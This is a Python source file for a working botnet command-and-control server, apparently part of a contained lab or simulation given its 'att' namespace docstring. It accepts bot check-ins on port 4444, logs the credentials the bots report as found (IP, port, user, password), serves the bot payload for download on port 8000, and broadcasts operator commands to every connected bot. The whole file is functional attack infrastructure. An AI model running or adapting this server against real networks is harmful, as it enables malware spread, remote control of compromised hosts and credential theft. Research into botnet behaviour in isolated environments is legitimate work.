"""Attacker infrastructure in the run's 'att' namespace: the bots' C2 (TCP 4444), the loader's download
server (TCP 8000, serves bot.py) and a command channel for the campaign driver.

Usage: python3 c2.py RUNDIR   (commands: lines appended to RUNDIR/c2.cmd; bot events: RUNDIR/c2.log)"""
import asyncio, json, os, sys, time

RUN = sys.argv[1]; CMD = os.path.join(RUN, 'c2.cmd'); LOG = open(os.path.join(RUN, 'c2.log'), 'a', buffering=1)
BOT = open(os.path.join(os.path.dirname(os.path.abspath(__file__)), 'bot.py'), 'rb').read()
bots = {}


def log(**k):
    LOG.write(json.dumps(dict(t=time.time(), **k)) + '\n')


async def bot(r, w):
    name = None
    try:
        async for line in r:
            p = line.decode(errors='replace').split()
            if not p:
                continue
            if p[0] == 'HELLO':
                name = p[1]; bots[name] = w; log(ev='hello', bot=name)
            elif p[0] == 'PING':
                w.write(b'PONG\n'); await w.drain()
            elif p[0] == 'FOUND':
                log(ev='found', bot=name, ip=p[1], port=int(p[2]), user=p[3], pw=p[4])
    except Exception:
        pass
    if name:
        bots.pop(name, None); log(ev='gone', bot=name)


async def dl(r, w):
    try:
        await r.readuntil(b'\r\n\r\n')
        w.write(b'HTTP/1.0 200 OK\r\nContent-Length: %d\r\n\r\n' % len(BOT) + BOT); await w.drain()
    except Exception:
        pass
    w.close()


async def commands():
    open(CMD, 'a').close(); pos = 0
    while True:
        with open(CMD) as f:
            f.seek(pos); new = f.read(); pos = f.tell()
        for line in new.splitlines():
            if line.strip():
                for n, w in list(bots.items()):
                    try:
                        w.write((line.strip() + '\n').encode()); await w.drain()
                    except Exception:
                        pass
                log(ev='cmd', cmd=line.strip(), bots=sorted(bots))
        await asyncio.sleep(0.5)


async def main():
    await asyncio.start_server(bot, '0.0.0.0', 4444)
    await asyncio.start_server(dl, '0.0.0.0', 8000)
    await commands()

asyncio.run(main())
